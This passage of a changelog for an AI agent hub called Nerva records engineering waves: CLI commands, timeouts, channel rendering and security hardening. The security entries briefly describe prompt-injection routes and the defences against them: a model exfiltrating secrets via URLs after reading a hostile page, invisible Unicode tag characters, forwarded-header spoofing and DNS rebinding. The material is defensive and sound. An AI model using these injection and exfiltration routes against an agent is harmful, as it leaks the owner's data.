  recorded on the refusal path too and `audited` is *reported* rather than assumed.
  Email stays out, exactly as it is out of `ChannelManager.send`.
- `GET /api/channels/targets` and `POST /api/channels/send` (both admin).
- `nerva send --channel <id> <message>`; `nerva send --list` now enumerates configured
  destinations as well as inbox threads, and names the missing piece for one that is not
  ready (`no owner chat is configured (autonomy.owner_chat_id)`).

**Fixed while building**

- `--list` degrades instead of dying on a hub that does not serve the destinations route;
  losing the inbox listing because the other half is unavailable is not acceptable.
- The owner-chat environment read goes through `env_str`, keeping the raw-env ratchet flat.

**Assessment**

- H018 and H480 stay **partial**. H018 asks for *any* configured platform: Slack and
  Discord are reply-only through the `channel.reply` broker and cannot be addressed.
  H480 also wants a body from a file or stdin, a subject, `MEDIA:` attachments, distinct
  0/1/2 exit codes, and to work with **no gateway running** — ours goes through the HTTP
  API, so it needs the hub up.
- Named and not done: `JobRunner._send` still carries its own copy of the destination
  resolution; unifying it is a separate change so this one does not collide with #1070.


### Wave 2026-09-08b — the two ledgers answer questions instead of being read

`BACKLOG.md` (~957 KB, ~176K tokens) and the Hermes absorption ledger (1.4 MB JSON,
~355K tokens) are together larger than every other document in this repo, and neither is
ever needed whole. `docs/AI_CONTEXT.md` has said so since the 2026-08-27 re-measure, and
the files kept being read whole regardless — there was no other way to answer "what is
still open".

**Added**

- `scripts/backlog.py` — `counts`, `open [--section]`, `show <ID|Lnnn>`, `sections`,
  `find <regex> [--open-only]`. Parses the file's own grammar: a column-0 checkbox is a
  row, the indented lines under it are its body, its id is the first `PREFIX-nn` in the
  leading bold span. Lettered families (`SEC-B5`, `GAP-4`) count as ids; rows without one
  stay addressable by line number.
- `scripts/ledger.py` — `stats`, `clusters`, `list --cluster --decision --effort`,
  `show <name>` over the absorption ledger, where "work" means `copy` + `update` only.
- `tests/test_context_query_tools.py` (20) — pins both parsers against a plain grep of the
  real documents, and pins the size ratios themselves, so a regression that starts printing
  bodies fails CI instead of quietly restoring the old cost.

**Measured**

- Every open backlog row: **3.7 KB vs 957 KB — 258×**.
- Ledger totals plus all 20 clusters: **1.1 KB vs 1.4 MB**.

**Changed**

- `CLAUDE.md`, `AGENTS.md`, `docs/AI_CONTEXT.md` and `docs/ARCHITECTURE.md` now say
  query-first, with the measured numbers attached rather than a bare instruction.

**Known limit**

- The absorption ledger has no per-row `status` field, so neither tool can say how many of
  the 476 work rows are already delivered. That needs a separate status pass.


### Wave 2026-09-08 — what the off-box proof run found

The wave-5 packets said "not proven on the RTX box". Most of them turned out not to need
it: a real Qwen3-0.6B on CPU (llama.cpp, ~30 tok/s) driving the real tool loop over the
real registry against live DuckDuckGo proved the fence, the taint, the SSRF refusals, the
front-door guards and the timeout floor on a GPU-less container. Five things that run
found are fixed here.

- **`web_search` results are now readable.** The keyless DuckDuckGo backend hands back its
  own redirector — `//duckduckgo.com/l/?uddg=…`, protocol-relative and scheme-less — which
  `web_extract`'s preflight refused as `bad_args`. So the model could search and never open
  what it found, and the tainted-turn rule ("only a URL `web_search` returned may be read")
  allowed an empty set in practice. `_search_duckduckgo` now unwraps the target at the
  parser: one hop only, http(s) with a host or nothing, and never double-decoded.
- **The tool loop's trail has a destination** (`agents/core/observability/tool_events.py`,
  `agents/core/routers/admin.py`, `nerva tools`). `AgentToolRuntime` emits a typed event per
  step — including the 5a `tool_result_untrusted` that says a result was fenced and the turn
  tainted — but `_emit` returns immediately with no sink and `Agent.generate_response`, the
  only production caller of `run`, never passed one. Every event was built and dropped, and
  the owner packet pointed at a timeline with nothing in it. Now a bounded, thread-safe ring
  buffer (500 events, monotonic per-name tallies that survive eviction) receives them, read
  back through `GET /api/admin/tool-events` (admin) and `nerva tools [--agent X]
  [--untrusted]`. Each field is re-bounded on the way in — a nested value is stored as its
  type name, never rendered — so a future emitter that forgets cannot leak a tool's
  arguments into a surface the owner reads casually.
- **The taint fence's granularity is stated and pinned.** It is per loop *iteration*, not per
  call: two `web_search` calls the model emits in one assistant turn both run and neither
  sees a tainted origin, because the batch is gathered concurrently and fenced afterwards.
  Defensible — everything in one batch was composed before any untrusted byte arrived — but
  the P24 packet claimed "one search per turn is the contract", which was false. The
  behaviour is unchanged, now documented at both seams and pinned by a test.
- **`JARVIS_CA_BUNDLE`** (`agents/core/http_client.py`). Every plugin client is built
  `trust_env=False` and therefore verifies against certifi alone, so behind a TLS-inspecting
  proxy or a private CA every outbound call failed, the search backend swallowed the error,
  and `web_search` answered `count: 0` — indistinguishable from "nothing found". The
  variable names the missing root (`SSL_CERT_FILE` is honoured as a second spelling). It can
  only ADD: there is no value of either that turns verification off, and a path that does not
  exist or a bundle that will not load degrades to the default store with a warning.
- **`docs/OWNER_TASKS.md` P24 / P25 / P26 rewritten** to say, leg by leg, what was proven
  off-box and what genuinely needs the owner's hardware, credential or judgement — including
  the one gap the run could not close: llama.cpp's server returns a thinking model's output
  inline as `<think>` in `content` rather than as `reasoning_content`, and on that shape the
  wave-5c guard does not fire. P26 now asks for the one artefact that would close it
  permanently: a raw captured stream from real LM Studio and real Ollama.
- Tests: `tests/test_tool_event_trail.py` (8), `tests/test_websearch.py` (+5),
  `tests/test_plugin_egress.py` (+5), `tests/test_nerva_cli.py` (+4),
  `tests/test_tool_result_taint.py` (+1).

### Wave 2026-09-07 — Hermes absorption, wave 5c: the deep model finishes the hard question

- **Reasoning-aware timeout floor** (`agents/core/orchestrator.py`, `agents/core/llm/moe_routing.py`,
  `agents/core/agent.py`, `agents/core/agent_runtime.py`, `agents/core/settings_db.py`). One flat
  `agents.agent_timeout_seconds` (120) used to cut every route, so the local thinking models
  (qwen3, deepseek-r1, gpt-oss) died at two minutes on exactly the hard questions. Now
  `_agent_call_timeout(route_name=…, model=…)` returns `(seconds, floor)`: the `local-deep` route,
  or a model whose family is in `REASONING_FAMILIES` (`is_reasoning_model`, vendor prefix and
  `:tag` tolerated), gets `agents.reasoning_timeout_seconds` (600), never below the flat value and
  never above 3,600 s; the tool loop's deadline follows the turn's (`wall_seconds`, capped the same
  way); a timeout reply names the budget; `_last_timeout_floor` is recorded per agent. Both settings
  are seeded in a new `agents` category the HUD settings panel renders with no frontend change.
  Finite and setting-bounded on purpose: a wedged local backend holds the turn lease for at most
  the setting, under the e-stop.
- **Cloud model families in the compaction window table** (`agents/core/context_compressor.py`).
  Since HA-0.3 the tool loop budgets its transcript from `window_for(model)`, and the table knew
  seven local families only, so every Claude / Gemini / GPT tool loop compacted against ~24k of a
  200k–1M window. Added, vendor-documented and dated (`WINDOWS_VERIFIED`): `claude-opus-4`,
  `claude-sonnet-4`, `claude-haiku-4`, `claude-3` 200,000; `gemini-2.5`, `gemini-3`, `gemini-2.0`
  1,048,576; `gpt-5` 400,000; `gpt-4.1` 1,047,576; `gpt-4o` 128,000; `o3`, `o4` 200,000;
  `deepseek-v3`, `deepseek-chat`, `deepseek-reasoner` 128,000; `grok-4`
  256,000; `llama-4` / `llama4` 1,000,000; `gpt-5-chat` 128,000. A `vendor/` prefix (OpenRouter
  style) is stripped before matching; the table is split into `LOCAL_WINDOWS` and `CLOUD_WINDOWS`
  so the conservative-default test keeps measuring the local median; the unknown-local default
  stays 32,000. Qwen3-235B is deliberately absent: its 131,072 is YaRN-only (32,768 native) and
  the prefix strip would have handed a wrong-large figure to a local LM Studio route.
- **Thinking-exhausted guard** (`agents/core/llm/base.py`). A generation that hit `max_tokens`
  with reasoning but no visible answer returned `""` — a blank bubble indistinguishable from
  "the model said nothing". It now returns `THINKING_EXHAUSTED_REPLY`, a `⚠️` reply that names the
  cause and the remedy; degraded by the H23.12 contract — scored as a failed generation (no
  learning review, zero living-memory reward, a failed interaction), never mistaken for an
  answer — and never leaking the chain of thought. Warm-up treats it as a loaded model (the one
  token went to reasoning, so the weights are resident). The Ollama stream now reads Ollama's
  native `thinking` key beside `reasoning_content`, so the guard fires on a real Ollama stream.
  Coverage: LM Studio generate / stream / tool turn and the Ollama stream; the two non-streaming
  Ollama paths still answer blank on the same condition — named, not done. The clean-finish
  reasoning-only branch and the repetition-flood branch are unchanged. Also named and not done:
  the continuation chain and the one empty retry.
- **Stated cost of the reasoning floor.** A deep turn longer than the turn lease's 180 s wait
  makes a second message on the same channel session — `/stop` included — answer busy until the
  deep turn ends; `nerva estop` and the API stay reachable. Dispatching the admin slash commands
  ahead of the lease is the named follow-up. The floor is decided on the prompt the agent
  actually routes on and the model the router returns, not on the raw user text.
- Tests: `tests/test_reasoning_timeout.py` (16), `tests/test_thinking_exhausted_guard.py` (9), `tests/test_context_compaction_policy.py` (+15), `tests/test_tool_loop_compaction.py` (+1), `tests/test_o26_f2_settings_seed.py` (+2), `tests/test_agent_runtime_v2.py` (+1, the stream turn), `tests/test_llm_thinking_leak.py` (+1), the reasoning-only row of `tests/test_llm_tool_protocol.py` rewritten to the named reply. Not proven on the RTX box against a real thinking model —
  `docs/OWNER_TASKS.md` P26.

### Wave 2026-09-07 — Hermes absorption, wave 5b: the front door refuses by default

> **Breaking default on upgrade.** An existing Telegram install with a bot token, no
> `TELEGRAM_ALLOWED_USER_IDS` and no `JARVIS_CHANNEL_PAIRING` setting used to answer
> anyone; after this update it **holds unknown senders — the owner included — until they are
> paired**. Before restarting: put your own id in `TELEGRAM_ALLOWED_USER_IDS`, or pair yourself
> from the HUD Pairing card / the `t.me/<bot>?start=<token>` deeplink right after. A Discord
> token with pairing switched off now refuses to boot unless `JARVIS_CHANNEL_OPEN=1` is
> acknowledged. `docs/OWNER_TASKS.md` P25 has the exact steps.

- **Pairing ON by default** (`agents/core/channels/pairing.py`, `agents/core/boot_guards.py`).
  `pairing_enabled()` is `env_flag("JARVIS_CHANNEL_PAIRING", True)`; `JARVIS_CHANNEL_PAIRING=0`
  turns it off, and a typo in either flag refuses boot like the other posture flags. A new boot
  guard, `assert_guarded_channels`, refuses to start a chat channel whose token is set but nothing
  guards it (an allowlist with at least one id, pairing, or the explicit acknowledgement
  `JARVIS_CHANNEL_OPEN=1`, which prints a `[SECURITY]` line); the refusal names the channel and
  the remedies, never the token. The guard runs again from the lifespan once `.env` is loaded
  (`assert_front_door`, together with the two list parse checks), because the early pass runs
  before `.env` and the documented install puts the tokens there. The webhook map and the IMAP
  inbox count as front doors; Slack is outbound-only today; the email sender is the bare
  address parsed from `From` (forgeable without DMARC — held like a stranger, never treated as
  authenticated). An allowlisted owner passes the gate without a pairing record, so an upgrade
  with `TELEGRAM_ALLOWED_USER_IDS` set keeps its owner reachable. Discord threads `sender` so
  pairing can hold a Discord stranger; `/status` channel rows carry `held_senders` (a count of
  holds, never a word of what was said); pairing-code guesses are budgeted store-wide.
- **Reverse-proxy trust is a CIDR allowlist** (`agents/core/proxy_trust.py`). `JARVIS_TRUSTED_PROXIES`
  (comma-separated networks or addresses; `*`, `/0` and more than 64 entries refused) replaces the
  bare `JARVIS_TRUSTED_PROXY=1` switch, which let any LAN host that could set `X-Forwarded-For:
  127.0.0.1` ride the localhost auth bypass and dodge the throttle. Forwarding headers are honoured
  only from a peer inside the list; the chain is walked right-to-left past trusted hops (an
  all-trusted chain yields the hop the proxy saw, never a typed leftmost value; every hop must
  parse as an address); an untrusted peer with forwarding headers still fails closed for the
  localhost gate and is bucketed by its socket address for the rate limiter. An entry must be
  the proxy's own address: one wider than /24 (v6: /64) is warned about by position. The legacy flag now means "loopback only" and warns
  once. A malformed list refuses boot naming the variable, never the value.
- **Host-header guard** (`agents/core/host_policy.py`, a middleware ahead of the rate limiter).
  DNS rebinding turns a page on the attacker's domain into a same-origin client of the local API;
  the `Host` header carries the attacker's name and nothing legitimate ever does. Accepted: loopback
  names, IP literals (a LAN install reached by its address keeps working with no configuration),
  the bind and the server address, and `JARVIS_ALLOWED_HOSTS` entries (`nerva.<tailnet>.ts.net`,
  a Caddy name). Everything else is `400 host not allowed` with the header never echoed;
  `/healthz`, `/readyz`, `/metrics` are exempt; `*` and wildcards in the list refuse boot.
  No WebSocket route exists today; a future one must call `host_accepted` itself, since the HTTP middleware would not cover it.
- Tests: `tests/test_default_deny_front_door.py` (44), `tests/test_trusted_proxies.py` (15), `tests/test_host_header_guard.py` (23), `tests/test_o26_f6_boot_guards.py` (+6), plus the rewritten proxy cases in `tests/test_admin_guard_hf7.py`, `tests/test_rate_limit_hf2.py`, `tests/test_audit_fixes_2026_07.py`. Not proven on the RTX box against a real proxy or a second Telegram
  account — `docs/OWNER_TASKS.md` P25.

### Wave 2026-09-07 — Hermes absorption, wave 5a: what the model reads is data

- **Untrusted tool results are fenced and taint the turn** (`agents/core/agent_runtime.py`,
  `agents/core/security/quarantine.py`, `agents/core/tool_rpc.py`). The tool loop is an ingress
  like recall, but a tool result was spliced into the transcript as-is. `register_tool(...,
  untrusted_output=True)` declares that a tool returns content from outside the box; the loop then
  fences the result as `<<UNTRUSTED source=<tool>>> … <<END UNTRUSTED>>` (JSON verbatim — no
  datamarking, the model must still parse it) and raises the turn's recall taint, so an action
  built from it queues for approval. The same happens for any tool when the injection scanner
  flags the content, and when a handler declares `tainted: true` in its result (the handler runs
  in a child task, so its own context mark cannot reach the turn). The mark is raised from the
  loop's own context, carried into the context that awaits `run()`, and carried once more by
  `Orchestrator._call_agents_parallel` across its agent gather, so the turn that parses handoffs
  and actions sees it. Escalate-only: a trusted, clean result is byte-identical to before; a
  tool's own refusal (`ok: false`) is never fenced; duplicate-result stubs (HA-4f) are keyed on
  the raw bytes; a fenced result that compaction folds is fenced again; a payload spelling the
  fence's own markers is flagged; the `tool_result_untrusted` event carries reasons and flag
  names, never content. The registry-planning projection keeps the declaration.
- **`web_search` / `web_extract`** (`agents/core/web_tools.py`, new). Two ungated,
  `untrusted_output` ToolRPC tools over the existing `WebSearchPlugin`: search (Tavily, SearXNG or
  the keyless DuckDuckGo fallback; the missing `beautifulsoup4` is named as
  `websearch_unavailable`, never an empty "nothing found") and one-page extraction
  (`max_chars` 256–20,000 and at most 40 KB, a 15-minute per-server cache of 64 pages that never
  caches a refusal; SSRF refusal, egress refusal, fetch failure and a non-text answer are all
  `url_refused`). `fetch_page` now streams the body with a 2 MB read cap and a text-only
  content-type allowlist, so a hostile page cannot buffer the box. Two fences sit in front of
  the egress layers, because those bound *where* a request goes and not *what it carries*: a
  URL or a query carrying a value the secret broker knows is refused before it leaves
  (`secret_in_url` / `secret_in_query`); in a turn whose action origin is untrusted `web_extract`
  reads only URLs `web_search` returned on this server (`tainted_turn` — a search engine cannot
  mint a URL carrying the owner's data, a model that just read a page can); and once the turn
  has read untrusted content `web_search` refuses a further query for the same reason (the
  weaker channel, so gated on the narrower label: an inbound turn still gets its first search).
  Page reads dial through a dedicated `webread` egress identity (`agents/core/plugin_gate.py`):
  the first FULL-network manifest in the repo, because no allowlist can describe "the public
  web"; scope `PROCESSED` like the search it pairs with (a read whose request carries the URL
  and nothing else — `TRANSMITTED` stays reserved for the external-write surfaces the
  least-privilege profile fences). What still governs every fetch is per-hop SSRF resolution
  and IP pinning, the kernel's `plugin.egress` mediation (e-stop), the circuit breaker and the
  egress ledger, and the tool loop itself stays default-off. The HUD resolves `webread` through
  the search plugin (keyless, live). The tool-profile snapshot widens on purpose:
  operator/owner, operator/guest, inbound/owner and internal/system see the three new read
  tools; inbound/guest still sees `echo` and `time` only.
- **`search_memory` on the allowlist** (`agents/core/memory/rag_tool.py`). The hardened
  agentic-RAG tool (redaction of injection-flagged hits, per-hit taint verdict) is registered as
  an ungated ToolRPC tool over `orch.memory.recall`; fused hits are flattened (the body shipped
  once, capped at 600 chars and scanned in full before the cut; metadata forwarded through an
  allowlist so a redaction cannot be defeated by the same body riding under `metadata`), the
  result carries `tainted`, and the loop fences and marks the turn only when it is true — the
  owner's own clean memory reads like before. Both `text` and `name` are scanned; a redaction
  blanks them inside `metadata` / `properties` too.
- **The research task kind works.** `AutonomyCoordinator.build_executor._research` tested
  `hasattr(ws, "handle")`, a method the plugin never had, so every research / search / monitor /
  scan / lookup / check task was a permanent `noop`. It now calls `search` and returns the tainted
  rows — only over a configured backend (`TAVILY_API_KEY` / `SEARXNG_URL`): a task auto-runs
  under policy with nobody in the turn, so the keyless fallback stays with the interactive tool,
  where the owner asked and the tool loop is opt-in. `osint_enrich` is declared `untrusted_output`
  as its description always promised (dormant until a gated result is ever fed back to the model).
- Small hardening on the way: `PluginHTTPClient.close()` evicts only the registered instance;
  the search backends' error logs carry the exception type, never the query.
- Tests: `tests/test_tool_result_taint.py` (20), `tests/test_web_tools.py` (22), `tests/test_cdx7_rag_tool_scan.py` (+21), `tests/test_web_tools_wiring.py` (5), `tests/test_websearch.py` (+4), `tests/test_plugin_honesty.py` (+1). Not proven against a real search backend or with a live model choosing the
  tools — `docs/OWNER_TASKS.md` P24.

### Wave 2026-09-07 — Hermes absorption, wave 3a: the model's hands

- **`file_search`** (`agents/core/file_tools.py`, behind the same `JARVIS_FILE_TOOLS` flag).
  The model could read and list files but not *find* anything without walking the workspace
  file by file. A literal content search with `file_read`'s exact containment (roots, no
  symlink followed, secret-looking names skipped and counted, binaries and over-cap files
  skipped) and every bound reported: matches, matches per file, files visited, seconds. No
  regex and no ripgrep — a pathological pattern has no time bound in Python's `re`, and a
  binary dependency would not survive a fresh Windows/macOS install.
- **`session_search`** (`agents/core/memory/session_search.py`). Keyword search over the
  session snapshots in the data root: all keywords in one turn, most relevant then newest
  first, bounded snippets, caps reported. A turn the injection scanner flags is redacted and
  raises the turn's recall taint, exactly as `search_memory` does.
- **Loop breakers in the tool loop** (`agents/core/agent_runtime.py`). The third identical
  call (same tool, same arguments) is refused with a notice that says why; a fourth ends the
  turn with a named reply and a `tool_loop_repeated` event. The fifth consecutive failure of
  one tool ends the turn likewise (`tool_loop_failing`). Both limits are per runtime; `0`
  disables.
- Tests: `tests/test_file_search.py` (14), `tests/test_session_search.py` (11),
  `tests/test_tool_loop_repeats.py` (9). Not proven with a live model choosing the tools —
  `docs/OWNER_TASKS.md` P19.

### Wave 2026-09-07 — Hermes absorption, wave 3b: tool profiles

- **Least privilege at the moment of offering** (`agents/core/tool_profiles.py`). Every agent
  on every surface was offered the whole ToolRPC allowlist; mediation happened only at
  execution. A profile keyed by agent × surface × principal now decides what the model even
  sees: the owner at the HUD keeps everything; a guest at the HUD or the voice loop, the owner
  on an inbound channel and every unattended turn (heartbeats, jobs, workflows) get the
  ungated tools only — `llm.inbound_actuation` / `llm.internal_actuation` widen those to the
  gated, approval-bound ones; a guest on an inbound channel gets `llm.guest_tools` (default
  `echo`, `time`) and never a gated tool. A per-agent `tools:` list in `agents.yaml` narrows
  the posture and never widens it. A withheld tool is `tool_not_allowed` before the server;
  a turn offered nothing never enters the loop; a `tool_profile` event names the surface, the
  principal and what was withheld. The resolved sets over the live registry are pinned in
  `tests/_snapshots/tool_profiles.json` (`python tests/test_tool_profiles.py --update`).
- Tests: `tests/test_tool_profiles.py` (26).

### Wave 2026-09-07 — Hermes absorption, wave 4a: a channel says what it can show

- **Channel descriptor + outbound rendering** (`agents/core/channels/descriptor.py`,
  `agents/core/channels/render.py`). Telegram was sent the model's Markdown verbatim: an odd
  `*`, an unclosed code fence or a reply over 4,096 characters was an HTTP 400 and the owner
  saw nothing. A channel now declares its dialect and message cap; one renderer registry
  turns only balanced markers into markup, escapes text before any tag, and chunks on the
  source without ever splitting a code block open. `TelegramChannel.send` chunks, renders to
  HTML and resends a chunk Telegram still rejects as plain text — the words always arrive.
- **MCP client hardening** (`agents/core/mcp/client.py`, `agents/core/security/quarantine.py`).
  A bare tool name two servers offer is refused as `ambiguous_tool` instead of going to
  whichever server came first (`server/tool` or `server=` pins it). Unicode TAG characters —
  invisible on screen, readable by the model — are stripped from every ToolRPC result and
  every MCP call result.
- Tests: `tests/test_channel_render.py` (15), `tests/test_mcp_hardening.py` (6). Not proven
  against a real Telegram bot — `docs/OWNER_TASKS.md` P20.

### Wave 2026-09-07 — Hermes absorption, wave 4b: MCP trust tiers

- **`readOnlyHint` fail-closed** (`agents/core/mcp/client.py`, `agents/core/routers/mcp.py`).
  Every tool an MCP server listed could be called. A server now carries a trust tier:
  `read-only` (the default for every server added from now on) runs only a tool the server
  itself marked `annotations.readOnlyHint: true` and refuses the rest as `trust_denied` before
  any request leaves; `full` hands every call to the contract and kernel checks that already
  govern it. Annotations are captured from `tools/list` and shown per tool in the admin list;
  the tier is persisted and taken by the add route (an unknown tier is a 400). **Behaviour
  change:** a server config saved before this release loads as `full` with a warning in the
  log — set it explicitly. Nerva's own WorldView writer is pinned to `full` (kernel-gated).
- Tests: `tests/test_mcp_trust.py` (10). Not proven against a real MCP server —
  `docs/OWNER_TASKS.md` P21.

### Wave 2026-09-07 — Hermes absorption, wave 4c: replies written in place, MCP tool filters, the weekday heartbeat

- **Streaming replies on Telegram** (`agents/core/channels/telegram.py`,
  `Orchestrator.channel_handler`). The first token sends the message, later tokens edit it
  under Telegram's edit budget, the final text is rendered exactly as `send()` renders it,
  overflow follows as new messages; every step is best effort and never raises into the
  turn. Opened only on a channel whose descriptor says it can edit and only when the router
  would deliver; a silent turn leaves no placeholder. `channels.streaming_replies` (default
  on) turns it off.
- **Per-server MCP tool include / exclude** (`tools_allow` / `tools_deny` glob patterns):
  applied at `tools/list` and again at call time, a deny always wins, persisted with the
  config and taken by the add route.
- **The weekday heartbeat fires on the weekday** (BACKLOG HA-2c): `HeartbeatScheduler`
  passed cron's Sunday-based day-of-week straight to APScheduler's Monday-based one; it now
  uses the jobs engine's translation, and an unusable cron skips that heartbeat with a
  warning instead of raising.
- Tests: `tests/test_telegram_streaming.py` (10), `tests/test_mcp_tool_filters.py` (4),
  `tests/test_heartbeat_cron_dow.py` (2). Not proven on a real Telegram —
  `docs/OWNER_TASKS.md` P22.

### Wave 2026-09-07 — Hermes absorption, wave 4d: Slack and Discord renderers

- **Slack `mrkdwn` and Discord Markdown** (`agents/core/channels/render.py`, `slack.py`,
  `discord.py`). Slack gets `*bold*` / `_italic_` / `<url|text>` with `& < >` escaped, from
  balanced markers only; Discord renders Markdown itself and gets the source chunked at
  2,000; Slack chunks at 40,000. Both adapters declare their descriptor and send in order.
- Tests: `tests/test_channel_render_slack_discord.py` (5).

### Wave 2026-09-07 — Hermes absorption, wave 4e: a job does not wake the owner

- **Quiet hours for job deliveries** (`agents/core/autonomy/jobs.py`). A job's message that
  would land in the owner's night (the ambient quiet-hours window) is held and delivered by
  a flush pass once the night ends — in order, nothing lost, every delivery from hold a
  recorded run. An `urgent: true` action may still go at night but spends the daily
  interrupt budget, and waits when there is none. Daytime delivery is unchanged. The jobs
  snapshot and `nerva jobs list` show what is held and whether it is quiet hours now.
- Tests: `tests/test_job_quiet_hours.py` (9).

### Wave 2026-09-07 — Hermes absorption, wave 4f: per-tool caps and duplicate-result stubs

- **Two more guardrails in the tool loop** (`agents/core/agent_runtime.py`). A tool called
  past `llm.tool_loop_per_tool_cap` times in one turn (0 = off) is refused with a notice
  naming the limit; a successful result byte-identical to one already in the transcript is
  replaced by a "same as call N" stub, so the payload is not paid for twice. Error results
  are never stubbed.
- Tests: `tests/test_tool_loop_guardrails.py` (4).

### Wave 2026-09-07 — Hermes absorption, wave 4g: the ntfy channel

- **A push to the owner's phone with no bot and no account** (`agents/core/channels/ntfy.py`).
  `NTFY_URL` + `NTFY_TOPIC` (optional `NTFY_TOKEN`, `NTFY_TITLE`) wire an outbound-only
  channel: one POST per chunk, plain text, title and priority as headers. The topic is the
  identity on ntfy, so nothing inbound is ever read and the topic is never logged. Reached
  by escalations and by jobs (`"channel": "ntfy"`); every send crosses the manager's
  `channel.send` contract.
- Tests: `tests/test_ntfy_channel.py` (8). Not proven against a real ntfy server —
  `docs/OWNER_TASKS.md` P23.

### Wave 2026-09-07 — Hermes absorption, wave 4h: file_read reads a document

- **`.pdf` / `.docx` as text** (`agents/core/file_tools.py`). A document inside the roots is
  returned as its extracted text through the optional parsers the local-docs indexer already
  uses, under the same byte cap; `parser_missing` names the package when it is absent,
  `extraction_failed` a file that cannot be parsed, `raw: true` returns the bytes.
- Tests: `tests/test_file_read_documents.py` (5).

### Wave 2026-09-07 — Hermes absorption, wave 2a: the owner's own scheduled jobs

- **Owner-scheduled jobs** (`agents/core/autonomy/jobs.py`). Nerva parsed "every weekday at
  7" into cron and threw the result away; now the owner arms a job — a `remind`er (no model),
  an `ask` to one agent with a notepad kept between runs, the `brief` on their own time, or a
  governed `task` that still crosses the autonomy queue — from a blueprint or from parts.
  Every attempt is recorded; three consecutive failures pause the job and raise one incident;
  the e-stop pauses every job; one firing per five minutes at most; 50 jobs, 200 runs each.
  cron's Sunday-based day-of-week is translated to APScheduler's Monday-based names.
- Surface: `/api/jobs` (admin; list, blueprints, create, get, runs, pause, resume, run,
  delete — route snapshots reseeded), `nerva jobs …`, `/jobs` + `/remind <when> | <message>`
  in chat, and the **Jobs panel** in the HUD under Autonomy & Agents (list with state and
  last outcome, an amber warning when the scheduler is down, blueprint arming, run / pause /
  resume / delete with the backend's refusal words, attempts per job); bundle rebuilt.
- Found on the way: `HeartbeatScheduler.start` passes cron's day-of-week field straight to
  APScheduler, so a weekday heartbeat fires a day late (BACKLOG HA-2c).
- Tests: `tests/test_owner_jobs.py` (22), `tests/test_jobs_routes.py` (4), CLI and chat rows.
  Not proven on a running hub — `docs/OWNER_TASKS.md` P18.

### Wave 2026-09-07 — Hermes absorption, wave 1: the `nerva` command and the slash-command plane

- **`nerva` — one command for the whole product** (`agents/cli/`, `python scripts/nerva.py …`
  or `python -m agents.cli …`). A headless or SSH install could not be configured, diagnosed or
  recovered; now `doctor`, `status`, `config list|get|set|check`, `approvals
  list|accept|reject|defer|edit`, `kernel explain`, `logs`, `estop status|engage|resume`,
  `sessions`, `chat` and `completion bash|zsh`. Online verbs call the same admin/user-guarded
  routes the HUD calls with the same credentials, so they inherit the kernel and the approval
  queue; offline verbs read the same data root. `config set` validates against the declared
  schema and masks secrets on read; exit codes name the failure (3 no hub, 4 credential needed).
- **`kernel explain`** replays the real gates for an action without executing it — e-stop
  sentinel, mediation registry, policy tier, irreversibility, autonomy mode, approval floor —
  and says the running hub can only tighten the answer. Building it exposed a defect in
  `preview_task`: a READ_ONLY tier of 0 was falsy in `int(t.get("risk_tier", 3) or 3)` and
  previewed as money-grade; only an absent or unparseable tier falls back to 3 now.
- **Chat slash commands** (`agents/core/commands.py`): `/help`, `/status`, `/sessions` for anyone
  the channel admitted; `/pause`, `/stop`, `/resume` for the owner only. The orchestrator
  dispatches them before skills and the model on every surface; the turn carries a principal
  (Telegram owner allowlist / owner chat, or an admin token on the web door); a guest asking for
  an owner command is told so. `/stop` says that in-flight work still finishes.
- Tests: `tests/test_nerva_cli.py` (27), `tests/test_slash_commands.py` (12), plus the
  `preview_task` regression. Not proven against a running hub or a live channel —
  `docs/OWNER_TASKS.md` P17.

### Wave 2026-09-07 — Hermes absorption, wave 0.1: tools are alive on every backend

The absorption plan ([`docs/HERMES_ABSORPTION.md`](docs/HERMES_ABSORPTION.md), ledger in
[`docs/research/2026-09-07-hermes-absorption-ledger.json`](docs/research/2026-09-07-hermes-absorption-ledger.json))
opens with a defect, not a feature. `supports_tools = True` existed exactly once, on
`LMStudioBackend`, and `AgentToolRuntime.can_run()` fails closed on that flag — so an agent routed
to Claude, Gemini, OpenRouter or local Ollama silently lost every governed tool and answered as a
chat model, on exactly the path designed for heavy work.

- **`agents/core/llm/tool_dialects.py`** (new) translates the runtime's one OpenAI-shaped dialect
  into each provider's own and back: Messages-API `tool_use` / `tool_result` blocks (system lifted,
  parallel results merged into one user turn, ids the API would refuse replaced consistently on both
  sides); Gemini `functionDeclarations` projected onto the OpenAPI subset the API accepts
  (`additionalProperties`, `$schema`, `oneOf`, `const`, unknown formats folded or dropped;
  argument-free tools omit `parameters`), `functionCall` / `functionResponse` parts with thought
  signatures remembered per call id and echoed on replay, and no `cachedContent` on a tool turn
  because the API refuses tools beside a cache; Ollama `/api/chat` with object arguments and
  `tool_name` on results. Provider stop reasons map onto the shared vocabulary.
- `ClaudeBackend`, `GeminiBackend`, `OpenRouterBackend` and `OllamaBackend` declare
  `supports_tools = True` and implement `generate_tool_turn`; `VLMBackend` stays `False` on purpose.
  Every provider call still crosses `parse_openai_tool_calls`, the single fail-closed boundary, so a
  malformed Claude `input` or Gemini `args` reaches the runtime as `bad_tool_arguments` exactly as a
  malformed LM Studio call does. A provider failure returns a degraded `ToolTurn`; nothing raises
  into the loop. Auth-pool failover (H12.20) is shared with `generate` through one
  `_post_messages` on Claude and the existing rotation on Gemini.
- Tests: `tests/test_cloud_tool_turns.py` (39). **Not proven against a live provider** —
  `docs/OWNER_TASKS.md` P15.

The rest of wave 0 — the other things Nerva believed it did:

- **The model is told which skills exist (0.2).** `Agent.build_prompt` rendered an "Available
  skills" block from `context["skills"]` since the beginning and nothing set the key.
  `SkillLoader.prompt_catalog(agent_id)` is the producer — bounded, only skills the loader would
  execute (quarantined and sandboxed ones are never advertised), agent-scoped — and
  `Orchestrator._prompt_context` wires it without mutating the shared intent context;
  `llm.skills_in_prompt` turns it off. `tests/test_skills_in_prompt.py` (10).
- **The tool loop measures the transcript it grows (0.3).** A per-turn budget
  (`llm.tool_loop_context_tokens`, 0 = 75 % of the model window minus the output reserve) folds
  older tool results into ≤512-byte `TOOL RESULT COMPACTED` envelopes — never dropped or
  reordered, so provider pairing validation holds — and a transcript that still does not fit
  stops the loop with a named reply and a `tool_context_compacted{status=exhausted}` event.
  `tests/test_tool_loop_compaction.py` (5).
- **Being in a room is not being addressed (0.4).** `channels/group_policy.py` gates Telegram
  group traffic after the user allowlist: mention / `/cmd@bot` / reply / `text_mention` to
  answer (mention stripped), `TELEGRAM_ALLOWED_CHAT_IDS` (or `chat:thread`),
  `TELEGRAM_GROUP_REQUIRE_MENTION`, `TELEGRAM_GROUP_OBSERVE` (record as context, never answer,
